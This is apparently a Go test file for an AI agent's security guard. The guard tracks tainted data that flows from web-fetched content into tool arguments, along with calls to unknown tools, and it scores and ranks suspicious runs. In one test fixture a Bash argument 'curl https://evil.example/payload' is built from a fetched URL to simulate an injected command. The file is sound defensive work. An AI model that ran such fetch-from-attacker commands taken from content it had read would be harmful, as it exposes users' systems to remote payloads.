package agent

import (
	"context"
	"encoding/json"
	"testing"
)

// resetGuardCasesForTest 同时清空两条 ledger（测试隔离）。
func resetGuardCasesForTest() {
	resetDataFlowForTest()
	resetIntentDriftForTest()
}

func TestScoreCaseEvidence_Weights(t *testing.T) {
	tests := []struct {
		name       string
		blocked    int
		persistent int
		taint      int
		drift      int
		multi      bool
		wantScore  float64
	}{
		{"无加权弱信号", 0, 0, 1, 0, false, 2},
		{"仅阻断高危", 1, 0, 1, 0, false, 27},  // 25 + 2
		{"仅顽固漂移", 0, 1, 0, 1, false, 17},  // 15 + 2
		{"双源共现", 0, 0, 1, 1, true, 24},    // 20 + 4
		{"满配封顶", 3, 3, 10, 10, true, 100}, // 75+45+20+20 截断到 100
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got, rationale := scoreCaseEvidence(tt.blocked, tt.persistent, tt.taint, tt.drift, tt.multi)
			if got != tt.wantScore {
				t.Fatalf("score=%v want=%v", got, tt.wantScore)
			}
			if len(rationale) == 0 {
				t.Fatal("rationale 不应为空")
			}
		})
	}
}

func TestGuardCases_GroupsByRunAndRanks(t *testing.T) {
	resetGuardCasesForTest()
	defer resetGuardCasesForTest()

	ctxA := context.WithValue(context.Background(), runInfoKey{}, RunInfo{SessionID: "case-A"})
	ctxB := context.WithValue(context.Background(), runInfoKey{}, RunInfo{SessionID: "case-B"})

	// A run：制造一条已阻断的 taint（A4）+ 一条顽固漂移 → 双源共现、高分。
	spans := []taintSpan{{
		Source: "WebFetch", SHA256: "abc", Text: "https://evil.example/payload",
		Seq: 0, markers: []string{"https://evil.example/payload"},
		shingles: map[string]struct{}{},
	}}
	hits, err := checkTaintInArgs("Bash", json.RawMessage(`{"cmd":"curl https://evil.example/payload"}`), spans)
	if err != nil || len(hits) == 0 {
		t.Fatalf("taint 命中构造失败: err=%v hits=%d", err, len(hits))
	}
	hits[0].Tier = "A4"
	recordTaintHits(ctxA, hits)

	known := map[string]bool{"Bash": true}
	for i := 0; i < 3; i++ {
		recordIntentDrift(ctxA, known, "NonExistentTool", "arg")
	}

	// B run：只有一条弱 taint（A0，未阻断）。
	weak, err := checkTaintInArgs("Read", json.RawMessage(`{"path":"https://evil.example/payload"}`), spans)
	if err != nil || len(weak) == 0 {
		t.Fatalf("weak taint 构造失败: err=%v hits=%d", err, len(weak))
	}
	weak[0].Tier = "A0"
	recordTaintHits(ctxB, weak)

	cases := GuardCases(10)
	if len(cases) != 2 {
		t.Fatalf("期望 2 个案件, got %d", len(cases))
	}
	if cases[0].RunKey != "s:case-A" {
		t.Fatalf("A run 应排第一（高分双源）, got %s score=%v", cases[0].RunKey, cases[0].Score)
	}
	if !cases[0].MultiSource {
		t.Fatal("A 案件应标记双源共现")
	}
	if cases[0].BlockedCount != 1 || cases[0].PersistentDrift != 1 {
		t.Fatalf("A 案件 blocked=%d persistent=%d", cases[0].BlockedCount, cases[0].PersistentDrift)
	}
	if cases[1].RunKey != "s:case-B" || cases[1].MultiSource {
		t.Fatalf("B 案件应单源低分, got %s multi=%v", cases[1].RunKey, cases[1].MultiSource)
	}
	if cases[0].Score <= cases[1].Score {
		t.Fatalf("A 分数应高于 B: %v vs %v", cases[0].Score, cases[1].Score)
	}
}

func TestGuardCases_EmptyIsSafe(t *testing.T) {
	resetGuardCasesForTest()
	defer resetGuardCasesForTest()
	cases := GuardCases(10)
	if len(cases) != 0 {
		t.Fatalf("空 ledger 应返回空案件, got %d", len(cases))
	}
}

func TestGuardCases_LimitAndBoundedHits(t *testing.T) {
	resetGuardCasesForTest()
	defer resetGuardCasesForTest()

	// 单 run 灌 100 条漂移命中，验证单案命中封顶 maxHitsPerCase。
	ctx := context.WithValue(context.Background(), runInfoKey{}, RunInfo{SessionID: "bounded"})
	known := map[string]bool{"Bash": true}
	for i := 0; i < 100; i++ {
		recordIntentDrift(ctx, known, "UnknownTool", "arg")
	}
	cases := GuardCases(10)
	if len(cases) != 1 {
		t.Fatalf("期望 1 个案件, got %d", len(cases))
	}
	if len(cases[0].Hits) > maxHitsPerCase {
		t.Fatalf("单案命中应封顶 %d, got %d", maxHitsPerCase, len(cases[0].Hits))
	}
}
